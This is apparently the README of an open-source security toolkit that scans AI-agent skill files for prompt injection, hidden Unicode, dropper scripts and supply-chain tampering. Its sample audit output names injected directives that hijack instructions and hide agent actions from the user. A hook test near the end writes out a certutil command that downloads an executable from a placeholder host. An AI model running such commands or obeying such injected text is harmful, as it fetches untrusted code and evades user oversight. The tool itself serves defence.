<div align="center">

<img src="docs/images/hero-banner.svg" width="100%" alt="antigravity-skillkit v0.2.0 — Security scanner, Unicode sanitizer, SHA-256 lockfile, SkillBloat auditor, ML trigger router & 12 universal 80/20 skills for Antigravity IDE" />

<br />

<p>
  <img src="docs/images/badge-audit.svg" alt="agyskill audit 100/100 (A)" />
  &nbsp;
  <img src="docs/images/badge-budget.svg" alt="SkillBloat saved 91.0% (818 tokens)" />
</p>

<p>
  <strong>Audit third-party AI agent skills. Sanitize hidden Unicode. Pin SHA-256 lockfiles. Route with calibrated ML.</strong><br />
  Offline Rust CLI (<code>agyskill</code> v0.2.0, <strong>2.99 MB</strong>, 13 subcommands) + cross-platform <code>PreToolUse</code> command guard + 12 universal 80/20 <code>SKILL.md</code> skills for <strong>Antigravity IDE</strong>, Claude Code, Codex, Cursor, Windsurf, and Gemini CLI.
</p>

<p>
  <a href="https://rudra496.github.io/antigravity-skillkit/"><strong>Live Docs &amp; ML Sandbox</strong></a> &nbsp;&middot;&nbsp;
  <a href="#quick-install"><strong>Quick Install</strong></a> &nbsp;&middot;&nbsp;
  <a href="#agyskill-cli-13-subcommands"><strong>Rust CLI</strong></a> &nbsp;&middot;&nbsp;
  <a href="#verified-v020-benchmarks"><strong>Ablation &amp; OOD</strong></a> &nbsp;&middot;&nbsp;
  <a href="#12-universal-8020-skills"><strong>12 Skills</strong></a> &nbsp;&middot;&nbsp;
  <a href="COMPLIANCE.md"><strong>Google ToS</strong></a> &nbsp;&middot;&nbsp;
  <a href="CHANGELOG.md"><strong>Changelog</strong></a>
</p>

</div>

---

## Why `antigravity-skillkit` Exists

Installing community `SKILL.md` packs blindly breaks in three measurable ways:

1. **Supply-chain risk:** Third-party skills are executable dependencies — invisible/Trojan-Source bidi Unicode (`CVE-2021-42574`), prompt-injection overrides, remote shell droppers, `package.json` `postinstall` hooks, unpinned `npx -y` MCP servers, secrets, and the *Lethal Trifecta* (private data + untrusted input + outbound egress).
2. **SkillBloat & trigger collisions:** Globally mounting 40+ skill descriptions burns baseline context on every turn and triggers the wrong skill — or blindly routes unrelated prompts.
3. **macOS/Claude-only assumptions:** Many installers rely on bash symlinks that fail on Windows without Developer Mode, omit Antigravity's native `plugin.json` / `hooks.json` / `skills.json` schema, and ship zero tamper verification or ML evaluation.

| Capability | Plain `SKILL.md` dumps | Scanner-only repos | `antigravity-skillkit` v0.2.0 |
| --- | :---: | :---: | :---: |
| Offline audit + SARIF 2.1.0 + Lethal Trifecta + MCP/JS rules | No | Yes | **Yes (`agyskill audit`)** |
| Trojan-Source / ZWSP / mid-file BOM auto-sanitizer | No | Rare | **Yes (`agyskill sanitize`)** |
| Pure-Rust FIPS 180-4 SHA-256 lockfile & tamper verifier | No | No | **Yes (`lock` / `verify`)** |
| Token-budget (`SkillBloat`) progressive-disclosure auditor | No | No | **Yes (`agyskill budget`)** |
| Calibrated ML router + ablation + OOD abstention (`0.04–0.08 ms`) | No | No | **Yes (`collide` / `route` / `eval`)** |
| Multi-agent exporter (`cursor`, `windsurf`, `codex`, `claude`, `json`) | Rare | No | **Yes (`agyskill export`)** |
| Native Antigravity `plugin.json` + fail-safe `guard_hook.js` | Rare | No | **Yes (18/18 checks)** |
| Windows `install.ps1` (no admin symlink) + `install.sh` + release CI | Rare | N/A | **Yes (selective profiles)** |

<p align="center">
  <img src="docs/images/architecture.svg" width="100%" alt="antigravity-skillkit 4-stage architecture" />
</p>

---

## Quick Install

### Windows (PowerShell — no Admin or Developer Mode required)

```powershell
git clone https://github.com/rudra496/antigravity-skillkit.git
cd antigravity-skillkit

# Recommended 80/20 core profile (6 skills -> %USERPROFILE%\.gemini\config\skills)
powershell -ExecutionPolicy Bypass -File .\install.ps1 -Profile core

# Build offline Rust CLI (agyskill.exe) + install PreToolUse command guard hook
powershell -ExecutionPolicy Bypass -File .\install.ps1 -Profile all -WithRust -WithHook

# Pick explicit skills only, or target a single project workspace
powershell -ExecutionPolicy Bypass -File .\install.ps1 -Skills skill-auditor,sast-audit,ml-eval-lab -Target "$PWD\.agents\skills"
```

### macOS / Linux (Bash)

```bash
git clone https://github.com/rudra496/antigravity-skillkit.git
cd antigravity-skillkit

bash install.sh --profile core
bash install.sh --profile all --with-rust --with-hook

# Other SKILL.md agents (Claude Code, Codex, Cursor, Windsurf)
bash install.sh --profile core --target ~/.claude/skills --copy
```

### Selective 80/20 Profiles

| Profile | Count | Included Skills |
| --- | ---: | --- |
| `core` *(default)* | 6 | `skill-auditor`, `skill-router`, `systematic-debug`, `surgical-patch`, `tdd-ship`, `quality-gate` |
| `ml` | 6 | `ml-eval-lab`, `rag-llm-architect`, `spec-plan-build`, `perf-profiler`, `quality-gate`, `skill-router` |
| `security` | 6 | `skill-auditor`, `sast-audit`, `artifact-safety-re`, `systematic-debug`, `surgical-patch`, `quality-gate` |
| `all` | 12 | All 12 universal skills |

Tag-triggered release workflow ([`.github/workflows/release.yml`](.github/workflows/release.yml)) packages stripped Linux, macOS ARM64, and Windows x86_64 binaries with `SHA256SUMS.txt`. Clean uninstall: `.\install.ps1 -Uninstall` or `bash install.sh --uninstall`.

---

## `agyskill` CLI (13 Subcommands)

Single offline Rust binary (**2.99 MB** release build on Windows x86_64 — 4 direct crates, **zero network requests**, **zero `unsafe`**, **zero telemetry**):

```bash
# Security & Supply-Chain Integrity
agyskill audit [path] [--format text|json|sarif] [--fail-on critical|high|medium|low|none] [--ignore-file .agyskillignore]
agyskill sanitize [path] [--apply] [--exclude tests] [--format text|json]
agyskill lock [path] [-o agyskill.lock.json]
agyskill verify [agyskill.lock.json] [--path .] [--format text|json]

# SkillBloat & Calibrated ML Routing
agyskill budget [path] [--context-limit 128000] [--format text|json]
agyskill collide [path] [--threshold 0.25] [--format text|json]
agyskill route "<prompt>" [--path .] [--eval evals/triggers.json] [--top 3] [--ood-threshold 0.28]
agyskill eval evals/triggers.json [--path .] [--ood-threshold 0.28] [--format text|json]

# Authoring, Validation, Export & Ecosystem Index
agyskill validate [repo-root] [--format text|json]
agyskill init <skill-name> [--dir skills] [--with-script]
agyskill badge [path] [--kind audit|budget] [-o docs/images/badge.svg]
agyskill export [path] --target cursor|windsurf|codex|agents|claude|json [-o file]
agyskill index [--category security|engineering|ml|design|research|creator] [--license mit|apache] [--search <q>]
```

### Live Security & Supply-Chain Proof

```text
$ agyskill audit tests/fixtures/malicious-skill --fail-on high
agyskill audit  target=tests/fixtures/malicious-skill
  files=1  trust_score=0/100 (F)  critical=4 high=2 medium=0 low=0

  [CRITICAL] PI-001 SKILL.md:8  Prompt-injection pattern attempting to hijack instruction hierarchy.
  [CRITICAL] PI-001 SKILL.md:9  Prompt-injection pattern attempting to hijack instruction hierarchy.
  [CRITICAL] PI-002 SKILL.md:9  Instruction attempting to conceal agent actions from the user.
  [CRITICAL] SH-001 SKILL.md:11 Remote script piped directly into an interpreter (supply-chain dropper pattern).
  [HIGH    ] PI-003 SKILL.md:8  Suspicious directive hidden inside an HTML comment.
  [HIGH    ] UNI-001 SKILL.md:10 Hidden Unicode control character detected (ZWSP U+200B).

$ agyskill verify agyskill.lock.json --path .
agyskill verify  PASS  lockfile=agyskill.lock.json  (0 tampered/drifted files)

$ agyskill route "what is the weather forecast in Tokyo tomorrow" --path . --eval evals/triggers.json
agyskill route  ABSTAIN (out-of-domain)  sig=0.203 < thr=0.28  (0.04 ms)
```

---

## Verified v0.2.0 Benchmarks

Every metric below is executed directly against this repository (CI checks both `ubuntu-latest` and `windows-latest`):

- **Self-audit (`agyskill audit .`, auto-loading [`.agyskillignore`](.agyskillignore)):** `58` files scanned, **`100/100 (A)`**, `0` findings (`tests/fixtures/malicious-skill` fails with exit `1`, `0/100 (F)`).
- **Unicode sanitizer (`agyskill sanitize . --exclude tests`):** `58` files scanned, `0` hidden/bidi chars found.
- **Manifest & link validation (`agyskill validate .`):** `12` skills checked, **`0` errors, `0` warnings**.
- **SHA-256 supply-chain lockfile (`agyskill.lock.json`):** `12` skills, `14` files, `root_digest=8b9c7955623abdd4` (`PASS`).
- **SkillBloat token budget (`agyskill budget . --context-limit 128000`):** `818` always-on est. tokens (`0.639%` of 128k window) vs `9,095` eager (**`91.0%` baseline context saved**).
- **Trigger collisions (`agyskill collide . --threshold 0.25`):** `0` HIGH, `0` MEDIUM, `1` LOW cross-ref (`sast-audit <-> skill-auditor`, `cos=0.2571`).

### Hard 96-Case ML Routing Ablation & OOD Rejection (`evals/triggers.json`)

Strict **Leave-One-Out Cross-Validation** (`84` varied/hard in-domain prompts = 7 per skill + `12` out-of-domain `ABSTAIN` prompts; zero train/test leakage; `1,860.3 ms` full 4-model CV sweep; **`0.04–0.08 ms`** single-query latency):

| Model | Top-1 | Top-3 | MRR | Macro-F1 |
| --- | ---: | ---: | ---: | ---: |
| `BM25 only` | `92.9%` | **`97.6%`** | `0.9531` | `0.9279` |
| `TF-IDF Cosine only` | **`94.0%`** | `96.4%` | **`0.9598`** | **`0.9410`** |
| `Multinomial NB only` | `86.9%` | `96.4%` | `0.9223` | `0.8665` |
| `Ensemble (0.60/0.30/0.10 cal)` | **`94.0%`** | `96.4%` | `0.9578` | **`0.9410`** |

- **OOD Rejection (`thr=0.28`):** **`100.0%` (`12/12`)** &nbsp;|&nbsp; **In-Domain False-Abstain:** **`0.0%` (`0/84`)**
- *Calibration note:* Scale-aligning components via `scale_max` and smoothing NB (`T=3.0`) lifted the ensemble from `91.7%` (uncalibrated `0.40/0.30/0.30`) to `94.0%`, matching `TF-IDF Cosine only` (`79/84`) while trailing it by `0.0020` MRR — we publish the honest ablation instead of cherry-picking.
- **Automated tests:** `13/13` Rust unit tests (incl. **NIST FIPS 180-4 SHA-256** vectors, lockfile tamper test, Unicode sanitizer, `init`/`badge`, `SC-001`/`MC-001/002`/`SA-008`), `4/4` Python unittest (incl. 2-hop SQLi, TLS, JWT, path traversal, SARIF 2.1.0), `18/18` Node `guard_hook.js` assertions (incl. Windows LOLBins, exfil, PowerShell UTF-8 BOM stdin, `--explain`, fail-safe), `sast_audit.py skills/` `0` findings, and `26/26` README local link checks.

---

## 12 Universal 80/20 Skills

| Skill | Category | What It Solves | Helper |
| --- | --- | --- | --- |
| [`skill-auditor`](skills/skill-auditor/SKILL.md) | Security | Pre-install audit, sanitize, lockfile pin, `postinstall`/MCP checks & Lethal Trifecta | `agyskill audit`/`sanitize`/`lock` |
| [`skill-router`](skills/skill-router/SKILL.md) | Meta / ML | Kill SkillBloat, collision check, LOO-CV ablation, OOD threshold & multi-IDE export | `agyskill budget`/`eval`/`export` |
| [`systematic-debug`](skills/systematic-debug/SKILL.md) | Engineering | Evidence-first root-cause debugging (repro &rarr; isolate &rarr; fix &rarr; proof) | — |
| [`surgical-patch`](skills/surgical-patch/SKILL.md) | Engineering | Minimal-diff bug fixing preserving surrounding contracts & formatting | — |
| [`tdd-ship`](skills/tdd-ship/SKILL.md) | Engineering | Red-green-refactor TDD + empirical verification-before-completion | — |
| [`sast-audit`](skills/sast-audit/SKILL.md) | Security | Python AST multi-hop taint audit (SQLi, CMDi, SSRF, TLS, JWT, path traversal, SARIF) | [`sast_audit.py`](skills/sast-audit/scripts/sast_audit.py) |
| [`ml-eval-lab`](skills/ml-eval-lab/SKILL.md) | ML / Data | Leakage checks, temporal/group CV, calibration (Brier, ECE), AUC, bootstrap CI | [`ml_metrics.py`](skills/ml-eval-lab/scripts/ml_metrics.py) |
| [`rag-llm-architect`](skills/rag-llm-architect/SKILL.md) | AI / LLM | Hybrid BM25 + dense RAG (RRF), groundedness eval & indirect prompt-injection defense | — |
| [`spec-plan-build`](skills/spec-plan-build/SKILL.md) | Architecture | Spec &rarr; architecture decision &rarr; atomic parallelizable tasks &rarr; checkpointing | — |
| [`quality-gate`](skills/quality-gate/SKILL.md) | Verification | Adversarial 5-dimension weakest-link review (&ge; 9.5/10 ship bar) | — |
| [`perf-profiler`](skills/perf-profiler/SKILL.md) | Performance | Measure-first backend latency, SQL `EXPLAIN ANALYZE`, LCP/CWV & heap profiling | — |
| [`artifact-safety-re`](skills/artifact-safety-re/SKILL.md) | Security | Authorized static triage of binaries, APKs, WASM, wheels & ASARs (ToS-safe) | — |

Interactive hook test: `echo "certutil -urlcache -f https://x.invalid/a.exe" | node scripts/guard_hook.js --explain`.

---

## Compliance, Credits & Docs

- [COMPLIANCE.md](COMPLIANCE.md) — Google Antigravity Terms of Service verification matrix (official extension mechanisms only; zero OAuth extraction, runtime patching, or proxying).
- [CREDITS.md](CREDITS.md) — 19 credited open-source ecosystem repos with `2027-01-01` stars and SPDX license flags (zero copied third-party skill packs).
- [CHANGELOG.md](CHANGELOG.md) · [SECURITY.md](SECURITY.md) · [CONTRIBUTING.md](CONTRIBUTING.md) · [docs/LAUNCH_PLAYBOOK.md](docs/LAUNCH_PLAYBOOK.md)
- [Interactive Docs, Live Scanner & ML Router Sandbox](https://rudra496.github.io/antigravity-skillkit/)

<div align="center">
  <sub>MIT License &copy; 2027 <a href="https://github.com/rudra496">Rudra Sarker</a> &middot; Built for clean, auditable, low-bloat AI agent workflows.</sub>
</div>
